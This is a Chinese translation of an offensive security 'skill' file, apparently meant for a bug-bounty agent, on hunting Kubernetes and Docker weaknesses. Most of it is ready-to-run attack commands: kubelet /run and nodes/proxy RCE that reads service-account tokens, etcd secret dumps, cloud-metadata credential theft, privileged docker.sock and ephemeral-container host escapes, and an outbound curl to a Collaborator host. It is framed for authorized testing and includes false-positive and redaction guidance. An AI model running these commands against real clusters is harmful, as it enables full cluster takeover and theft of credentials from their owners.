---
name: hunt-k8s
description: "Hunt Kubernetes & Docker — API anonymous access, kubelet 10250 exec (SPDY/WebSocket, NOT plain POST) and the simpler /run primitive, etcd 2379 unauth, dashboard skip-login, RBAC misconfig, secret/SA-token abuse, docker.sock host escape, runc/container-escape (Leaky Vessels CVE-2024-21626), API-server-mediated nodes/proxy RCE, EphemeralContainers node-shell, bound/projected SA-token audience+expiry abuse, admission-controller bypass, Helm/Tiller remnants. Use when target runs containerized infra, exposes K8s ports (6443/10250/10255/2379/8443), or cloud metadata reveals K8s service accounts."
sources: hackerone_public, cve_database, kubernetes_security_research, portswigger_research
report_count: 18
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-k8s/SKILL.md](../../../../skills/hunt-k8s/SKILL.md)

# HUNT-K8S — Kubernetes 与 Docker 安全

## 高价值目标

K8s API 匿名 cluster-admin = 完全控制集群。docker.sock + RCE = 宿主机 root。创建一个特权 pod 或通过 kubelet `/run` 获得 shell，就能把一个发现项转变为全面失陷。

**价值最高的发现项：**

- **K8s API 匿名 cluster-admin**——`system:anonymous`/`system:unauthenticated` 被绑定到高权限角色（经典错误配置：`system:anonymous` 出现在指向 `cluster-admin` 的 `ClusterRoleBinding` 中）→ 完整的 `kubectl`。仅仅匿名返回 `200` 不是这个（见误报章节）。
- **Kubelet `10250` exec/run**——`/run` 直接返回命令输出；`/exec` 是 SPDY/WebSocket 流（见阶段 3）。两者任一个 → 任意 pod 内 RCE → 窃取该 pod 的 SA token。
- **由 API server 介导的 kubelet RCE**——`/api/v1/nodes/<node>/proxy/run/...` 使用你的（低权限）token _穿过_ API server 到达 kubelet；如果 RBAC 授予 `nodes/proxy`，无需直接接触 10250 即可获得 pod RCE。2024–2026 年的首要攻击向量。
- **etcd `2379` 未认证**——存储了所有 Secret（SA token、TLS 密钥、应用凭据），通常为明文（除非设置了 `EncryptionConfiguration`）→ 完整的凭据转储。
- **docker.sock 暴露**——SSRF/LFI/RCE 触达 `/var/run/docker.sock` → 创建 `--privileged` 容器，绑定挂载宿主机 `/` → 宿主机 root。
- **通过 runc 的容器逃逸**——Leaky Vessels（CVE-2024-21626）：`WORKDIR`/`process.cwd` 指向泄露的 `/proc/self/fd/<n>` 宿主机 FD → 从攻击者控制的镜像/exec 逃逸到宿主机 root。
- **SA token 滥用**——自动挂载的 token 位于 `/var/run/secrets/kubernetes.io/serviceaccount/token`；在声称影响之前，用 SelfSubjectRulesReview 检查其真实授权。
- **K8s Dashboard 跳过登录 / 无 token API**——无需认证即可访问完整的集群管理 UI。

---

## OOB / 确认闸门（先读这一节）

K8s 发现项属于 RCE/凭据泄露级别。本仓库规则：**证明状态变更或数据读取，绝不凭状态码推断。**

- `/api/v1/namespaces` 返回 `200` 并**不**意味着 cluster-admin。API server 会向*任何*能够到达 `list namespaces` 的主体返回 `200` 加经 RBAC 过滤的列表（通常是空的 `items: []`）——对少数资源的匿名读取很常见且影响很低。先用 **SelfSubjectRulesReview / SelfSubjectAccessReview** 确认真实权限，然后实际读取一个 Secret 值。
- **10255（只读）与 10250（exec）经常被混淆。** 10255（HTTP，无认证）仅是信息泄露——它有 `/pods`、`/stats`、`/metrics`，没有 exec/run。10250（HTTPS）才是 `/run` 和 `/exec` 所在之处。不要因为命中 10255 就报告“kubelet RCE”。
- **盲打/出站向量需要 OOB。** 如果你利用 SSRF→IMDS→K8s，或利用 pod 的出站，要用 Burp Collaborator / interactsh 子域确认出站跳转（例如通过 `/run` 从 pod 内执行 `curl http://<token>.<collab>`）。响应延迟或回显的 URL 不构成证据。
- **影响证据 = 产物本身。** exec：字面的 `id`/`hostname` 输出。etcd/Secret：解码后的 token 字节（报告中打码）。docker.sock 逃逸：宿主机文件内容（节点的 `/etc/hostname`，与容器自己的不同）。
- 当你有创建权限时，使用**专用测试命名空间 / 测试 pod**；绝不要 exec 进生产工作负载来“证明”RCE——如果策略允许，列出 pod，并在你启动的 pod 中 exec 只读的 `id`，或仅限执行一次非破坏性的 `id` 然后停止。

---

## 阶段 1——指纹识别与端口发现

```bash
# Common Kubernetes / container ports
PORTS="443,6443,8443,8080,10250,10255,10256,2379,2380,4194,9090,9100,30000-30010"
nmap -sV -p $PORTS $TARGET 2>/dev/null | grep open

# API server fingerprint — the /version endpoint is anonymous on most clusters
curl -sk "https://$TARGET:6443/version"        # {"major":"1","minor":"29","gitVersion":"v1.29.x"...}
curl -sk "https://$TARGET:6443/api"             # APIVersions list, even pre-auth
curl -sk "https://$TARGET:6443/healthz"

# Cloud metadata pivot (reach K8s SA / node creds from an SSRF foothold)
curl -s "http://169.254.169.254/latest/meta-data/iam/security-credentials/" # AWS EKS (IMDSv1)
TOK=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 60") # IMDSv2
curl -s -H "X-aws-ec2-metadata-token: $TOK" "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
curl -s "http://169.254.169.254/metadata/instance?api-version=2021-02-01" -H "Metadata: true"      # Azure AKS
curl -s "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" -H "Metadata-Flavor: Google" # GKE
```

记下 `gitVersion`——它决定下面每个 CVE 是否适用。

---

## 阶段 2——Kubernetes API 匿名 / 低权限访问

```bash
SRV="https://$TARGET:6443"

# 1. What am I? (anonymous → "system:anonymous")
curl -sk "$SRV/apis/authentication.k8s.io/v1/selfsubjectreviews" -X POST \
  -H 'Content-Type: application/json' \
  -d '{"apiVersion":"authentication.k8s.io/v1","kind":"SelfSubjectReview"}'

# 2. What can I actually DO? (the only honest privilege check)
curl -sk "$SRV/apis/authorization.k8s.io/v1/selfsubjectrulesreviews" -X POST \
  -H 'Content-Type: application/json' \
  -d '{"kind":"SelfSubjectRulesReview","apiVersion":"authorization.k8s.io/v1","spec":{"namespace":"default"}}'

# 3. Targeted access check for the crown-jewel verbs
for R in secrets pods nodes/proxy pods/exec; do
  curl -sk "$SRV/apis/authorization.k8s.io/v1/selfsubjectaccessreviews" -X POST \
   -H 'Content-Type: application/json' \
   -d "{\"kind\":\"SelfSubjectAccessReview\",\"apiVersion\":\"authorization.k8s.io/v1\",\"spec\":{\"resourceAttributes\":{\"verb\":\"create\",\"resource\":\"${R%%/*}\",\"subresource\":\"${R#*/}\"}}}" \
   | grep -o '"allowed":[a-z]*' | sed "s#^#$R #"
done

# 4. Only if access review says allowed — read a real Secret to prove impact
curl -sk "$SRV/api/v1/secrets" | python3 -c 'import sys,json;d=json.load(sys.stdin);print(len(d.get("items",[])),"secrets")'
# decode one value (redact before reporting):
# echo '<base64>' | base64 -d
```

**CVE-2018-1002105**（`gitVersion` < v1.10.11/1.11.5/1.12.3）：API server 的代理升级缺陷允许未认证/低权限用户以 API server 的身份升级到后端（kubelet/聚合 API）请求 → cluster-admin。在阶段 1 中对 `gitVersion` 做指纹识别；如果存在漏洞，这是单点影响最高的发现项。

---

## 阶段 3——Kubelet（端口 10250）——先 `/run`，正确使用 `/exec`

本技能的早期版本把 `/exec` 当作普通 `POST` 发送，并期望返回 `id` 输出。**那是错误的。** `/exec` 是一个 SPDY/WebSocket *流式*端点：普通 POST 会返回一个**302 重定向到流位置**（例如 `/cri/exec/<token>`），然后你必须用 SPDY/WebSocket 客户端去读取它。运行旧 curl 的操作者什么也看不到，于是错误地断言 kubelet 已修补。

```bash
SRV="https://$TARGET:10250"

# Enumerate pods (auth varies; many kubelets allow anonymous read here)
curl -sk "$SRV/pods" | python3 -m json.tool 2>/dev/null \
  | grep -E '"namespace"|"name"|"containerName"' | head -40

NS=default; POD=target-pod; CTR=app

# --- PRIMITIVE A: /run — returns command output DIRECTLY (no stream handling) ---
# This is the simple correct primitive. Use this first.
curl -sk -X POST "$SRV/run/$NS/$POD/$CTR" -d "cmd=id"
curl -sk -X POST "$SRV/run/$NS/$POD/$CTR" -d "cmd=cat /var/run/secrets/kubernetes.io/serviceaccount/token"

# --- PRIMITIVE B: /exec — SPDY/WebSocket stream, NOT a plain POST ---
# Option 1: kubeletctl handles the stream transport for you (recommended)
#   kubeletctl --server $TARGET exec "id" -p $POD -c $CTR -n $NS
#   kubeletctl --server $TARGET scan rce         # finds every exec-able pod
# Option 2: raw — the POST returns a 302 to a stream path; -v to see Location, then
#   read it with a SPDY3.1/WebSocket client (wscat / websocat), e.g.:
#   curl -sk -i -X POST "$SRV/exec/$NS/$POD/$CTR?command=id&input=1&output=1&tty=0"   # shows 302 Location
#   websocat -k "wss://$TARGET:10250/cri/exec/<token-from-Location>"

# Container logs (read-only, no stream)
curl -sk "$SRV/containerLogs/$NS/$POD/$CTR"

# Read-only kubelet 10255 — INFO DISCLOSURE ONLY, no exec/run. Do not call this "RCE".
curl -s "http://$TARGET:10255/pods" | python3 -m json.tool 2>/dev/null | head
curl -s "http://$TARGET:10255/metrics" | head
```

**CVE-2020-8558**（宿主机网络信任）：在受影响的 kube-proxy 上，绑定到节点 `127.0.0.1` 的服务（包括只读 kubelet 和其他仅限 localhost 的服务）会通过节点 IP 变得可从其他 pod/相邻主机访问，破坏了 localhost 信任边界——这是一条通往原以为仅限回环的 kubelet/etcd 的横向路径。

---

## 阶段 4——由 API Server 介导的 Kubelet RCE（`nodes/proxy`）

当 10250 被防火墙挡住，但你持有一个拥有 `nodes/proxy` 的 token（即使只是低权限 pod SA）时，可以**穿过 API server** 路由 exec：

```bash
SRV="https://$TARGET:6443"; H="-H \"Authorization: Bearer $TOKEN\""
NODE=$(curl -sk -H "Authorization: Bearer $TOKEN" "$SRV/api/v1/nodes" | grep -o '"name":"[^"]*"' | head -1 | cut -d'"' -f4)

# /run via the node proxy → output comes straight back
curl -sk -X POST -H "Authorization: Bearer $TOKEN" \
  "$SRV/api/v1/nodes/$NODE/proxy/run/$NS/$POD/$CTR" -d "cmd=id"

# enumerate every pod on a node via the proxy
curl -sk -H "Authorization: Bearer $TOKEN" "$SRV/api/v1/nodes/$NODE/proxy/pods"
```

任何已绑定角色中的 `nodes/proxy` 实际上等同于节点范围的 RCE。**CVE-2022-3294**（kube-apiserver 节点地址校验）：已认证用户可以把 API server 的代理连接重定向到它能到达的任意主机/IP（代理到内部的 SSRF / 节点冒充）——只要你能影响节点地址或使用代理子资源，就与此相关。

---

## 阶段 4b——Ingress-NGINX “IngressNightmare”（CVE-2025-1974）

能触达 ingress-nginx admission controller（`:8443`，通常仅在集群内部，但有时会暴露）的未认证攻击者，可通过为 Ingress 对象构造的 `AdmissionReview` 注入任意 NGINX 配置 → 在 controller pod 内 RCE，而该 pod 的 service account 权限很高 → 完全控制集群。对 controller 版本做指纹识别（`/healthz`、pod 镜像 tag），并映射到 <1.11.5 / <1.12.1。（CVE-2025-1974 关联 CVE-2025-1097/1098/24513/24514。）

## 阶段 5——etcd 未认证（端口 2379）

```bash
# etcd holds ALL cluster state. Secrets are plaintext UNLESS EncryptionConfiguration is set.
ETCDCTL_API=3 etcdctl --endpoints=http://$TARGET:2379 get / --prefix --keys-only 2>/dev/null | head -50
ETCDCTL_API=3 etcdctl --endpoints=http://$TARGET:2379 \
  get /registry/secrets --prefix 2>/dev/null | strings | grep -Ei 'token|password|tls.key|dockerconfig' | head -40

# HTTP/JSON gateway (key/range are base64; "Lw==" == "/")
curl -s "http://$TARGET:2379/v3/kv/range" -H 'Content-Type: application/json' \
  -d '{"key":"L3JlZ2lzdHJ5L3NlY3JldHM=","range_end":"L3JlZ2lzdHJ5L3NlY3JldHQ=","limit":20}' | python3 -m json.tool

# v2 (older clusters)
curl -s "http://$TARGET:2379/v2/keys/?recursive=true" | python3 -m json.tool 2>/dev/null | head
```

从 etcd 恢复出的 SA token → 在 API server 上重放（阶段 6）以确认授权。**误报：** etcd 对等端口 `2380` 返回 `200`，或要求 TLS 的端口返回握手错误，都不是未认证客户端访问——只有成功执行 `range`/`get` 并得到键数据才算。

---

## 阶段 6——Service Account Token 滥用（绑定 / 投影 Token）

```bash
# From RCE/LFI inside a pod:
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
API="https://kubernetes.default.svc"

# Modern tokens are BOUND (projected): they have an audience + short expiry. DECODE before claiming reuse.
echo "$TOKEN" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | python3 -m json.tool
# Look at: "aud" (must match the API server audience to be accepted),
#          "exp" (projected tokens rotate ~1h — a captured token may already be dead),
#          "kubernetes.io/serviceaccount" (pod/node binding — token dies with the pod).
# If aud is e.g. ["vault"] not the api-server audience, it will NOT authenticate to the API → not cluster impact.

# Honest privilege check, then prove with a real read
curl -sk "$API/apis/authorization.k8s.io/v1/selfsubjectrulesreviews" -X POST \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d "{\"kind\":\"SelfSubjectRulesReview\",\"apiVersion\":\"authorization.k8s.io/v1\",\"spec\":{\"namespace\":\"$NS\"}}"
curl -sk "$API/api/v1/namespaces/$NS/secrets" -H "Authorization: Bearer $TOKEN"
```

**EphemeralContainers node-shell 提权：** 拥有 `pods/ephemeralcontainers`（或 pod `create`）时，附加一个共享宿主机命名空间的调试容器以逃出 pod：

```bash
kubectl debug node/$NODE -it --image=busybox      # mounts host root at /host → chroot /host
# or patch an ephemeral container with hostPID/privileged via the API:
curl -sk -X PATCH "$API/api/v1/namespaces/$NS/pods/$POD/ephemeralcontainers" \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/strategic-merge-patch+json' \
  -d '{"spec":{"ephemeralContainers":[{"name":"x","image":"busybox","command":["sleep","1d"],"securityContext":{"privileged":true}}]}}'
```

---

## 阶段 7——Docker Socket 暴露与 runc 容器逃逸

```bash
# docker.sock reachable (SSRF unix://, LFI of socket, or RCE on host)
curl -s --unix-socket /var/run/docker.sock http://localhost/v1.41/info
curl -s --unix-socket /var/run/docker.sock http://localhost/v1.41/containers/json

# Privileged container bind-mounting host root → read/write host fs (host escape)
curl -s --unix-socket /var/run/docker.sock -H 'Content-Type: application/json' \
  -X POST http://localhost/v1.41/containers/create?name=poc \
  -d '{"Image":"alpine","Cmd":["cat","/host/etc/hostname"],"HostConfig":{"Binds":["/:/host"],"Privileged":true}}'
curl -s --unix-socket /var/run/docker.sock -X POST http://localhost/v1.41/containers/poc/start
curl -s --unix-socket /var/run/docker.sock "http://localhost/v1.41/containers/poc/logs?stdout=1"
# Impact proof = the NODE's /etc/hostname (differs from the container's hostname).
```

**容器逃逸 CVE（依据 runc/版本判断）：**

- **CVE-2024-21626——“Leaky Vessels”（runc ≤ 1.1.11）：** 通过 `/proc/self/fd/<n>` 泄露的宿主机文件描述符允许恶意镜像（`WORKDIR /proc/self/fd/N`）或 `runc exec` 的 cwd 逃逸到宿主机文件系统 → 宿主机 RCE。仅在你控制镜像、且能影响 Dockerfile 的构建/镜像仓库表面上测试。
- **CVE-2019-5736（runc）：** 从你能 exec 进入的容器内部覆写宿主机 `/proc/self/exe`（runc 二进制）→ 下次调用 runc 时获得宿主机 root。适用于非常旧的 runc。
- **CVE-2022-0492（cgroups v1 `release_agent`）：** 拥有 `CAP_SYS_ADMIN`（或能够挂载 cgroupfs）的容器可写入会在宿主机执行的 `release_agent` → 逃逸。先检查容器 capabilities。

---

## 阶段 8——Dashboard、Admission、Helm/Tiller 残留

```bash
# Kubernetes Dashboard — correct API base is /api/v1/... UNDER the dashboard service.
curl -sk "https://$TARGET:8443/" | grep -i "kubernetes dashboard"
# token-less probe (skip-login or anonymous-bound dashboard SA):
curl -sk "https://$TARGET:8443/api/v1/secret/default"            # secrets list view
curl -sk "https://$TARGET:8443/api/v1/pod/default"               # pods list view
curl -sk "https://$TARGET:8443/api/v1/namespace"                 # namespaces
# (paths are <resource> not <resource>/<id>; a 200 with real items = unauth dashboard data access)

# Helm 2 / Tiller remnant — gRPC on 44134, historically NO auth → full cluster as Tiller's SA
nmap -p 44134 -sV $TARGET
# helm --host $TARGET:44134 ls   # if it answers, Tiller is exposed → install/delete any release

# Validating/Mutating admission webhooks — enumerate to find bypassable policy or SSRF-able webhook URLs
curl -sk "$SRV/apis/admissionregistration.k8s.io/v1/validatingwebhookconfigurations" -H "Authorization: Bearer $TOKEN"
# A webhook clientConfig.url pointing at an external/attacker-influenced host = SSRF/bypass surface.
```

---

## 利用链表

| K8s 发现项                        | 可串接至                                      | 影响                               |
| --------------------------------- | --------------------------------------------- | ---------------------------------- |
| API 匿名**且确认读取到 Secret**   | 提取 SA/TLS/应用凭据                          | 集群完全失陷                       |
| `nodes/proxy` token               | API server 介导的 `/run` → pod RCE → SA token | 节点级 RCE → 提权                  |
| Kubelet 10250 `/run`              | 任意 pod 内 exec → 窃取 SA token → API        | 集群权限提升                       |
| etcd 2379 未认证                  | 转储所有 Secret（若未加密）→ 重放 token       | 完整凭据转储                       |
| docker.sock                       | 特权容器 + 宿主机绑定挂载                     | 宿主机 root                        |
| CVE-2024-21626（runc）            | 恶意镜像/exec → 宿主机 FD 逃逸                | 容器 → 宿主机 root                 |
| EphemeralContainers / pods create | 特权/hostPID 调试容器                         | Pod → 节点逃逸                     |
| 投影 SA token（aud 匹配）         | 受其真实 RBAC 范围限制的 API 访问             | 取决于 RBAC——先验证                |
| Tiller 44134 暴露                 | 以 Tiller SA 执行 helm install                | 若 Tiller 有特权则为 cluster-admin |

---

## 误报排除要点

- **匿名 `200` ≠ cluster-admin。** 经 RBAC 过滤的列表返回 `200`/空的 `items`。需要先用 SelfSubjectRulesReview 展示动词，然后实际读取一次 Secret 值。
- **10255 ≠ 10250。** 只读 kubelet 没有 exec/run。“Kubelet RCE”必须来自 10250 上的 `/run` 输出或已完成的 `/exec` 流。
- **`/exec` 普通 POST 返回 302，而不是输出。** 看不到响应体并不等于“已修补”——先跟随流（kubeletctl/websocat）再做结论。
- **投影/绑定 SA token 可能已失效或受众不匹配。** 解码 `exp` 和 `aud`；Vault/OIDC 受众的 token 无法向 API server 认证。
- **关于 etcd 明文的假设。** 如果启用了 `EncryptionConfiguration`，etcd 中的 Secret 值是密文——没有展示解码字节之前，不要声称“明文密钥”。
- **受版本限制的 CVE。** 在断言 CVE-2018-1002105、-2024-21626、-2019-5736 等之前，先确认 `gitVersion`（阶段 1）/ runc 版本。版本匹配只是线索；PoC 输出才是证据。
- **Dashboard 在 HTML 外壳上返回 `200`** 只是登录页；只有在 `/api/v1/<resource>/<ns>` 下返回带真实资源 JSON 的 `200` 才能证明无 token 数据访问。

---

## 验证清单

- [ ] **API 匿名：** SelfSubjectRulesReview 显示特权动词，**且**实际读取到了一个真实 Secret 值（已打码）。
- [ ] **Kubelet：** 从 10250 `/run` 返回字面的 `id`/`hostname` 输出，或已完成的 `/exec` 流——而不是仅有一个 302。
- [ ] **nodes/proxy RCE：** 使用你的 token 通过 `/api/v1/nodes/<node>/proxy/run/...` 返回了命令输出。
- [ ] **etcd：** 展示了已解码的 Secret 字节（证明未加密且可读），而不只是键列表。
- [ ] **docker.sock / 逃逸：** 取回了节点宿主机文件内容（与容器不同），或 runc 逃逸 PoC 输出。
- [ ] **SA token：** 已解码并证明 `aud`/`exp` 有效；影响范围限定在其真实 RBAC 内。
- [ ] **OOB：** 任何出站/SSRF 跳转都通过 Collaborator/interactsh 子域确认。

**严重性：**

- API 匿名→Secret 读取、kubelet/nodes-proxy RCE、etcd 转储、docker.sock/runc 逃逸、CVE-2018-1002105：**严重**
- Dashboard 无 token 数据访问、暴露的 Tiller：**高危**
- 只读 kubelet 10255、匿名 `/version`/`/pods` 信息泄露：**中危**
